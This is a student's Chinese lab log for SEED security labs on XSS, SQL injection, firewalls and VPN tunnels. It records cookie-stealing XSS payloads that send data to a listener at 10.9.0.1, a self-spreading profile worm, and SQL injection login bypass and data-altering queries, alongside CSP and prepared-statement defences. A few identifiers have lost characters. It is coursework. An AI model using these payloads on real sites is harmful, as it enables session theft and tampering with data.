# 网络攻击与防御 · 实验二～五（记录与交付清单）

> 承接 `netsec-实验一.md`。课程：网络攻击与防御实验（任课教师：王逍），
> 身份目录 `/home/seed/161/exp1..exp5`，报告封面统一：班级 02、学号 20241120161、姓名 廖川缘、序号 30。
> 报告命名均为 `02+30+20241120161.docx`，按实验放在 `task/顺便完成网络攻防的作业/实验N/` 下。

## 交付清单

| 实验 | 手册（SEED 2.0） | 报告 | 页数 | 截图 |
|------|------------------|------|------|------|
| 实验一 环境变量与 Set-UID | Environment Variable and Set-UID | `实验1/02+30+20241120161.docx` | 22 | `screenshots/netsec1` 18 张 |
| 实验二 跨站脚本 XSS | Web_XSS_Elgg | `实验2/02+30+20241120161.docx` | 15 | `screenshots/netsec2` 15 张 |
| 实验三 SQL 注入 | Web_SQL_Injection | `实验3/02+30+20241120161.docx` | 14 | `screenshots/netsec3` 9 张 |
| 实验四 防火墙 | Firewall | `实验4/02+30+20241120161.docx` | 19 | `screenshots/netsec4` 12 张 |
| 实验五 VPN 隧道 | VPN_Tunnel | `实验5/02+30+20241120161.docx` | 20 | `screenshots/netsec5` 17 张 |

## 实验二（XSS，Elgg）

- 环境：`docker-compose` 启动 elgg(10.9.0.5) + mysql(10.9.0.6)，`/etc/hosts` 加 `www.seed-server.com`
- Task 1：samy 资料页注入 `<script>alert("XSS-161")</script>`，boby 访问时弹窗
- Task 2：`alert(document.cookie)` 读出 boby 的 `Elgg=` 会话 Cookie
- Task 3：`<img src=http://10.9.0.1:5555?c=...>`，本机 `nc -lknv 5555` 收到 Cookie
- Task 4/5/6：读取 `elgg.security.token` 与 `elgg.session.user`，Ajax 加好友、改资料、自传播蠕虫；
  charlie 访问 samy 页面后其资料被写入蠕虫代码，好友列表出现 samy
- Task 7 CSP：32a 无 CSP / 32b Apache 设 CSP / 32c PHP 设 CSP；
  用「Apache 访问日志」验证被拦脚本浏览器不会请求（32a 有 area5，32b/32c 没有）；
  改 32b 加 `*.example60.com`、改 32c 加 `nonce-222-222-222` 与 `*.example60.com` 后达标
- 3.8 Elgg 防范措施：写进预习（HTMLawed 与 htmlspecialchars 均被注释掉）
- 踩坑：蠕虫 JS 引号被多重转义导致语法错误；编辑器富文本模式会改写 payload，须用 Edit HTML

## 实验三（SQL 注入）

- 环境：`docker-compose` 启动 www(10.9.0.5) + mysql(10.9.0.6)，库 `sqllab_users`、表 `credential`
- Task 1：mysql 查询 6 名员工（Alice 20000、Boby 30000、Admin 400000 等）
- Task 2：登录绕过 `Admin'#`（网页与 curl 两种方式）；堆叠查询 `; DROP TABLE` 被 mysqli 拒绝
- Task 3：UPDATE 注入改 Alice 工资 99999、改 Boby 工资为 1、改 Boby 密码为 161 并登录成功
- Task 4：把 `unsafe_home.php` 与 `unsafe_edit_backend.php` 改为 prepared statement，
  两类注入均失效（登录返回 does not exist、工资保持 20000）
- 踩坑：`mysqli query()` 只允许单语句；PHP 改完要 `php -l` 与 `docker cp` 确认生效

## 实验四（防火墙）

- 环境：`seed-router`（10.9.0.11 / 192.168.60.11）+ hostA(10.9.0.5) + host1/2/3(192.168.60.5/6/7)
- Task 1.A：编译/加载/卸载 hello 内核模块
- Task 1.B：`seedFilter_done.c` —— `printInfo` 挂 5 个钩子、blockUDP(8.8.8.8:53)、
  blockPing(ICMP echo)、blockTelnet(TCP 23)，dig/ping/telnet 均被阻断
- Task 2.A/B/C：iptables 保护路由器（只放行 ping）、保护内网（FORWARD 方向控制）、保护内网 telnet 服务器
- Task 3.A/B：conntrack 查看 ICMP/UDP 表项与超时（30s）、有状态防火墙（NEW/ESTABLISHED）规则
- Task 4：`limit` 限速，12 个 ping 只有 5 个通过（58.33% 丢包）
- Task 5：`statistic nth` + DNAT 做 UDP 负载均衡
  - nth 模式：按每 3 个包轮询
  - random 模式：概率需递增 0.33 / 0.50 / 1.00，60 包实测分布 19/20/21（接近均分）
  - 重要观察：**同一源端口**连发 20 个包会全部落到同一后端（conntrack 复用该 UDP 流），
    说明 UDP 负载均衡的实际粒度是「流」而非「包」

## 实验五（VPN 隧道）—— Task 1~9 全部完成

- 环境：`client-10.9.0.5` + `server-router` + 内网 `host-192.168.60.5/6`，容器映射 `/dev/net/tun`
- Task 1：连通性验证（客户端可 ping 服务器、不可 ping 内网；服务器可 ping 内网）
- Task 2.a/b：`tun.py` 创建 tun0；改为 `liao%d` 得 liao0，配置 192.168.53.1/24 与路由
- Task 2.c/d：`tun_read.py` 解析读到的 IP 包源/目的地址；`tun_write.py` 写入构造的 ICMP 包
- Task 3/4/5：自写 `vpn_tunnel.py` 实现 IP-in-UDP 隧道，客户端 ping 192.168.60.5 成功（0% 丢包）
- Task 6 隧道中断：
  - 真实 telnet 会话：断隧道后输入**无回显**（截图 07/08 与 06 字节数完全相同）
  - TCP 长连接对照：中断期间 `sendall` 仍成功（进内核缓冲），恢复后服务端**一次收到 PKT-6/7/8**，
    连接全程未断（`client closed` 为客户端主动关闭）
  - 结论：TCP 连接不因隧道中断而断开，恢复后靠重传补发积压数据
- Task 7 主机 V 路由：
  - 有默认路由 → ping 通；删默认路由且无具体路由 → **100% 丢包**（回程无路）
  - 加 `192.168.53.0/24 via 192.168.60.11` → 恢复 0% 丢包
- Task 8 站点间 VPN（`docker-compose2.yml`）：
  - 站点 A 192.168.50.0/24（网关 10.9.0.12）、站点 B 192.168.60.0/24（网关 10.9.0.11）
  - baseline 100% 丢包 → 建隧道后**双向 0% 丢包**
  - 抓包证据：公网只有 `10.9.0.12.9090 > 10.9.0.11.9090: UDP, length 84`，
    隧道内层是 `192.168.50.5 -> 192.168.60.5`
- Task 9 TAP：
  - `tap.py` 用 `IFF_TAP` 读到完整以太网帧（`Ether / ARP who has 1.2.3.4 says 192.168.53.1`）
  - 伪造 ARP 回复后，`arping 1.2.3.4`（该地址不存在）收到 2 个应答，
    `2 packets transmitted, 2 packets received, 0% unanswered`

## 工程与脚本

| 文件 | 用途 |
|------|------|
| `script/netsec_common.py` | 按课程模板生成报告的公共库（封面/登记表/章节裁剪/插图/字体修正） |
| `script/build_netsec_doc.py` | 实验一报告（早期独立脚本） |
| `script/build_netsec_exp2.py` ~ `exp5.py` | 实验二~五报告生成 |
| `script/run_netsec_exp1.py` | 实验一截图与实验执行（分 a/b/c 三阶段） |
| `script/netsec_sources/` | 自写 C/Python/内核模块源码（seedFilter_done.c、vpnclient.py、vpnserver.py、tun_*.py 等） |

## 通用坑

1. 模板正文 run 的字体是 `-apple-system`，不处理会导致英文渲染成希腊字母 → 插入内容时强制宋体/Times New Roman。
2. xdotool 敲中文会掉字符、单引号会把 shell 挂住 → 终端命令一律 ASCII，payload 用 URL 编码变量。
3. 所有 SEED 2.0 网络实验共用 10.9.0.0/24 网段，必须一个实验一个 `docker-compose down` 后再起下一个。
4. 截图前先 `clear` 并控制输出行数（默认 21 行、缩小一档 25 行），网络类命令要留足 timeout 等待。

## 截图重做（2026-11-24，按老师要求补 161 路径）

老师明确要求：截图必须包含日期与目录路径，全部截图里都查不到学号后三位路径的按 60 分计。
原来的截图提示符只有 `seed@VM:~`，看不到 161，因此整体重拍。

- 提示符：`[$(date +%F)] \u@\h:\w\$ `，并 `PROMPT_DIRTRIM=0`。
  SEED 虚拟机的 `/etc/bash.bashrc`/`.bashrc` 里设了 `PROMPT_DIRTRIM=1`，
  目录一深（`~/161/exp4/Files/packet_filter`）就会被缩成 `~/.../packet_filter`，161 就丢了。
  片段写在 `~/.prompt161`，由 `.bashrc` source；root 也装了一份（`sudo -s` 后的截图同样带路径）。
- 每个实验都在 `~/161/expN` 下操作，`vmshot.Lab(cwd=...)` 一开终端就切目录并清屏，
  避免画面里残留一个只有 `~` 的提示符。
- 浏览器类截图（实验二）按老师建议「把操作窗口放在目录窗口上面」：终端窗口压到屏幕底部当「目录窗口」，
  Firefox 占上面，底部终端条里始终有 `[日期] seed@VM:~/161/exp2$`，并顺带显示本步的 curl 证据。

重拍脚本（都在 `script/` 下，可分阶段跑）：

| 脚本 | 用途 |
|------|------|
| `run_netsec_exp1.py` | 实验一 18 张（Task 1~9） |
| `run_netsec_exp3.py` | 实验三 9 张（含 prepared statement 改写与防护验证） |
| `run_netsec_exp4.py` | 实验四 13 张（内核模块、iptables、限速、负载均衡、钩子对照） |
| `run_netsec_exp5.py` | 实验五 17 张（TUN/TAP、UDP 隧道、断隧道、路由、站点间 VPN） |
| `run_netsec_exp2.py` | 实验二 CSP 5 张（浏览器 + 终端条布局） |

重拍后需要同步的数字：nth 负载均衡实测 20/13/9（18 个包未到达）；Task 6 中两张「同画面」
截图的字节数是 106279（不是原来的 119070）。
## 实验二 XSS 六张的重拍过程（2026-11-25）

- **必须用 Desktop/Labsetup-xss 这套 compose**：~/161/exp2/Labsetup 的库被我清过，
  profile 页不渲染 About me（没有 widget 实体），payload 写了也看不见。
- 登录：Firefox 100% 缩放下用户名框 (575,378)，输入用户名 → Tab → 密码 → 回车；
  四个账号密码统一用 SQL 文件重置为 seed（bcrypt 里的 $ 会被 shell 吃掉，必须走文件 + mysql < f.sql）。
- **提交资料表单的技巧**：Edit profile → 点 Edit HTML（100% 缩放在 (1020,444)）→
  在 textarea 里输入 payload → 点 Display name 输入框后按 **回车**，用浏览器的隐式提交
  绕开滚不到底部的 Save 按钮。
- 截图 03/05：samy 存 <script>alert(...)</script>，退出后用 boby 登录打开 /profile/samy，
  浏览器上半屏 + 底部终端条（[日期] seed@VM:~/161/exp2$）一起截。
- 截图 06：payload 改成 document.location='http://10.9.0.1:5555?c='+document.cookie，
  终端里 
c -lknv 5555 收到 GET /?c=Elgg=...，Referer 就是受害者访问的资料页。
- 截图 08/09（蠕虫）：HACKED-BY-161<script id="worm161">setTimeout(...,2000)</script>，
  用 lgg.security.token 的 ts/token 向 /action/profile/edit POST 自身 outerHTML。
  - 关键坑：内联脚本在页面 lgg 对象初始化之前执行，直接取 lgg.security.token 会 ReferenceError，
    必须 setTimeout 延迟 2 秒；
  - 实测结果：charlie 访问 samy 资料页后，自己的 About me 变成 797 字节的同一段代码，
    资料页显示 HACKED-BY-161（截图 08），编辑页能看到完整代码（截图 09）。
  - **加好友没成功**：本版本 Elgg（3.2+）把 riends/add 改成了 AddFriendController，
    走的是「好友请求」流程；GET/POST（都带 ts/token）调用后 lgg_entity_relationships 里始终没有记录，
    charlie 的 Friends 页仍是 No friends yet。报告里如实记录了这点，并删掉了原来那张
    「好友列表出现 samy」的图。
## 学号用户（2026-12-01，按老师模板「创建自己的学号用户作为 victim/攻击者」）

模板的实验二、实验三正文要求「创建自己的学号用户，作为本次实验的victim/攻击者」，原先用的是预置账号，本次补做：

- **实验二（Elgg）**：新建用户 20241120161（密码 161）。Elgg 关闭了注册，直接复制 samy 的实体与元数据，
  注意两点：① 不要复制 samy 的 description（会把蠕虫代码带进新用户，导致资料页 PHP 500）；
  ② owner_guid/container_guid 要与 samy 一样设为 0。受害者页面右上角显示 Account 即已登录。
- **实验三（SQLi）**：在 credential 表新增员工 20241120161（ID=161，工资 161000，密码 sha1('161')），
  以它作为攻击者完成 3.1/3.2/3.3，并在 Task 4 用它验证 prepared 语句的防护效果。

重拍（实时操作 + 逐张看图）：
- 实验二： 3、 5、 6、 8、 9、10 六张，受害者全部换成 20241120161；
- 实验三： 1（表中多出学号员工一行）、 5、 6、 7、 8、 9。

实测结果：蠕虫把受害者的 description 写成 799 字节，并在 lgg_entity_relationships 里建立
61(friend)59（受害者与 samy 成为好友）；SQL 注入后 20241120161 工资 161000 → 99999，
应用 prepared 语句后注入无效、工资保持 161000。

**注意**：虚拟机桌面分辨率已变为 1462×809，实验二/三这批新图是 1462×809，
实验一/四/五仍是早期 1088×624，报告里尺寸不统一（内容不受影响）。